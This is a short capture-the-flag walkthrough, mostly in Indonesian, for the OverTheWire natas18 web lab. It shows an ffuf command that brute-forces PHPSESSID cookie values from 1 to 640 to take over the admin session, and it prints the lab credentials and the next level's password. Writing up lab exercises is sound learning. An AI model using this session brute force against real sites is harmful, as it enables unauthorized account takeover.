# soal
Username: natas18
URL:      http://natas18.natas.labs.overthewire.org

# solve
- login with cred natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ
- terdapat web yang dimana login admin ditentukan oleh value cookie=<angka_random> dari 1-640
- jadi kita hanya perlu melakukan brute force fuzzing saja dengan ffuf
- buat terlebih dahulu wordlistnya 1 - 640
  ```bash
  seq 1 640 > /tmp/ids.txt
  ```
- bruteforce fuzz
  ```bash
  ffuf -u http://natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ@natas18.natas.labs.overthewire.org/ -H "Cookie: PHPSESSID=FUZZ" -w /tmp/ids.txt -fr "You are logged in as a regular user"
  ```
  outputnya: ```119```
- lalu tinggal copy paste ke cookie webnya dan berhasil mendapatkan password natas19
  ```bash
   You are an admin. The credentials for the next level are:
   Username: natas19
   Password: tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
  ```

# flag
tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
